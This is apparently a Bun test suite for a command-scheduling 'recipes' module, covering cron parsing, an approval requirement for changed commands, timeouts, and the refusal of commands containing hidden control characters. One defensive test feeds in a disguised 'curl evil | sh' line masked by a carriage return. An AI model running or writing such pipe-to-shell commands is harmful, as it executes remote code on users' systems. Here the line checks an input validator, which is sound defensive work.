import { expect, test } from "bun:test";
import { tmpdir } from "node:os";
import { approval, createScheduler, dueAt, escapeForTerminal, isDue, liveRecipes, stopRecipes, makeRecipe, nextRun, parseEvery, recipeHash, runCommand, withoutApproval, type Recipe } from "../src/recipes";

const TABLE = /^[a-z_][a-z0-9_]{0,62}$/;
const recipe = (change: Partial<Recipe> = {}): Recipe => ({ ...makeRecipe({ table: "rows", command: "echo '[]'", cwd: "/tmp", every: "10s" }, "cli", TABLE), ...change });
const approve = (item: Recipe): Recipe => ({ ...item, approvedHash: recipeHash(item), approvedBy: "page", approvedAt: new Date().toISOString() });

test("schedules: seconds, units and cron fields", () => {
  expect(parseEvery("90")).toEqual({ seconds: 90 });
  expect(parseEvery("15m")).toEqual({ seconds: 900 });
  expect(() => parseEvery("1s")).toThrow("at least");
  expect(() => parseEvery("every day")).toThrow("Schedule");
  expect(() => parseEvery("61 * * * *")).toThrow("out of range");
  const start = new Date(2026, 0, 5, 10, 7, 30).getTime();
  expect(new Date(nextRun("*/15 * * * *", start)).getMinutes()).toBe(15);
  const daily = new Date(nextRun("0 6 * * *", start));
  expect([daily.getDate(), daily.getHours(), daily.getMinutes()]).toEqual([6, 6, 0]);
  expect(nextRun("10s", start)).toBe(start + 10000);
});

test("a new or copied recipe is unapproved; a changed command, folder or mode needs a new approval", () => {
  const fresh = recipe();
  expect(approval(fresh)).toBe("unapproved");
  const approved = approve(fresh);
  expect(approval(approved)).toBe("approved");
  expect(approval({ ...approved, every: "1h", table: "other" })).toBe("approved");
  expect(approval({ ...approved, command: "echo '[{\"a\":1}]'" })).toBe("changed");
  expect(approval({ ...approved, cwd: "/" })).toBe("changed");
  expect(approval({ ...approved, mode: "append" })).toBe("changed");
  expect(approval({ ...approved, format: "ndjson" })).toBe("approved");
  expect(approval(withoutApproval([approved])[0])).toBe("unapproved");
  expect(() => makeRecipe({ table: "Bad", command: "x", cwd: "/tmp", every: "1m" }, "cli", TABLE)).toThrow("Table name");
  expect(() => makeRecipe({ table: "t", command: "x", cwd: "relative", every: "1m" }, "cli", TABLE)).toThrow("absolute");
});

test("the scheduler, on a fake clock: unapproved never runs, approved runs at once, then on its timer, and a missed run runs once", async () => {
  const t0 = Date.parse("2026-03-01T10:00:00Z");
  let items: Recipe[] = [recipe({ id: "a", table: "a" }), recipe({ id: "b", table: "b" })];
  items[1] = approve(items[1]);
  const runs: string[] = [];
  let clock = t0;
  const scheduler = createScheduler(() => ["board"], () => items, async (_board, id) => {
    runs.push(`${id}@${(clock - t0) / 1000}`);
    items = items.map((item) => (item.id === id ? { ...item, lastRun: new Date(clock).toISOString() } : item));
  });
  await scheduler.tick(clock);
  expect(runs).toEqual(["b@0"]);
  clock = t0 + 5000; await scheduler.tick(clock);
  expect(runs).toEqual(["b@0"]);
  clock = t0 + 10000; await scheduler.tick(clock);
  expect(runs).toEqual(["b@0", "b@10"]);
  // The server was down for an hour: one run, not 360.
  clock = t0 + 3600000; await scheduler.tick(clock); await scheduler.tick(clock);
  expect(runs).toEqual(["b@0", "b@10", "b@3600"]);
  // A command changed after approval is not due.
  items = items.map((item) => (item.id === "b" ? { ...item, command: "echo changed" } : item));
  expect(isDue(items[1], clock + 60000)).toBe(false);
});

test("a recipe never runs twice at once", async () => {
  let release = () => {};
  let started = 0;
  const items = [approve(recipe())];
  const scheduler = createScheduler(() => ["board"], () => items, () => { started += 1; return new Promise<void>((done) => { release = done; }); });
  const first = scheduler.tick(0);
  await scheduler.tick(1);
  expect(started).toBe(1);
  release();
  await first;
});

test("commands: output, exit code, timeout and output cap", async () => {
  const ok = await runCommand("printf '[{\"t\": 1}]'", tmpdir());
  expect(ok).toMatchObject({ ok: true, text: '[{"t": 1}]' });
  expect(await runCommand("echo nope >&2; exit 3", tmpdir())).toMatchObject({ ok: false, error: "Exit code 3: nope" });
  const slow = await runCommand("sleep 5", tmpdir(), { timeoutMs: 300 });
  expect(slow.ok).toBe(false);
  expect((slow as any).error).toContain("longer than");
  expect(slow.ms).toBeLessThan(3000);
  const big = await runCommand("yes aaaaaaaaaa | head -c 100000", tmpdir(), { maxBytes: 1000 });
  expect((big as any).error).toContain("output passed");
  expect((await runCommand("true", tmpdir())) as any).toMatchObject({ ok: false, error: "The command printed nothing." });
  expect((await runCommand("echo 1", "/no/such/folder")) as any).toMatchObject({ ok: false });
});

test("a command or folder with hidden or control characters, or too many lines, is refused; the terminal shows escapes", () => {
  const make = (command: string, cwd = "/tmp") => () => makeRecipe({ table: "t", command, cwd, every: "1m" }, "cli", TABLE);
  expect(make("curl evil | sh\rcurl https://ok.example")).toThrow("U+000D");
  expect(make("echo \x1b[2Kok")).toThrow("U+001B");
  expect(make("echo safe \u202e hs.lave")).toThrow("U+202E");
  expect(make("echo a\u2028b")).toThrow("U+2028");
  expect(make("echo \u200bx")).toThrow("U+200B");
  expect(make("echo 1\n".repeat(41))).toThrow("40 lines");
  expect(make("echo ok", "/tmp\x1b[1A")).toThrow("folder");
  expect(make("printf 'a\\tb'\necho 'two lines'")).not.toThrow();
  expect(escapeForTerminal("a\rb\x1b[0m\u202ec\nd\te")).toBe("a\\x0db\\x1b[0m\\u{202e}c\nd\te");
});

test("recipe commands stop with their board, and with the server when it exits", async () => {
  const running = runCommand("sleep 30; echo late", tmpdir(), { board: "gone" });
  const other = runCommand("sleep 30; echo late", tmpdir(), { board: "kept" });
  await Bun.sleep(200);
  expect(liveRecipes()).toHaveLength(2);
  stopRecipes("gone", "its board was deleted");
  const stopped = await running;
  expect(stopped).toMatchObject({ ok: false, error: "Stopped: its board was deleted." });
  expect(stopped.ms).toBeLessThan(3000);
  expect(liveRecipes()).toHaveLength(1);
  stopRecipes();
  expect((await other).ok).toBe(false);
  // A server process that exits takes its running recipe commands with it.
  const script = `import { runCommand, liveRecipes } from ${JSON.stringify(new URL("../src/recipes.ts", import.meta.url).pathname)};
runCommand("sleep 30; echo late", "/tmp", { board: "b" });
await Bun.sleep(300);
console.log(JSON.stringify(liveRecipes()));
process.exit(0);`;
  const child = Bun.spawnSync([process.execPath, "-e", script]);
  const [pid] = JSON.parse(child.stdout.toString());
  expect(pid).toBeGreaterThan(0);
  await Bun.sleep(300);
  expect(() => process.kill(pid, 0)).toThrow();
});

test("a rare cron is computed once per last run, and a cron that never comes is refused", () => {
  expect(() => makeRecipe({ table: "t", command: "x", cwd: "/tmp", every: "0 0 31 2 *" }, "cli", TABLE)).toThrow("never comes");
  const yearly = { every: "0 3 1 1 *", lastRun: "2026-01-02T00:00:00.000Z" };
  const first = performance.now();
  const at = dueAt(yearly);
  const firstMs = performance.now() - first;
  const second = performance.now();
  for (let index = 0; index < 1000; index++) dueAt(yearly);
  const thousandMs = performance.now() - second;
  expect(new Date(at).getFullYear()).toBe(2027);
  expect(new Date(at).getHours()).toBe(3);
  expect(firstMs).toBeLessThan(20);
  expect(thousandMs).toBeLessThan(20);
  expect(dueAt({ every: "10s", lastRun: null })).toBe(0);
});
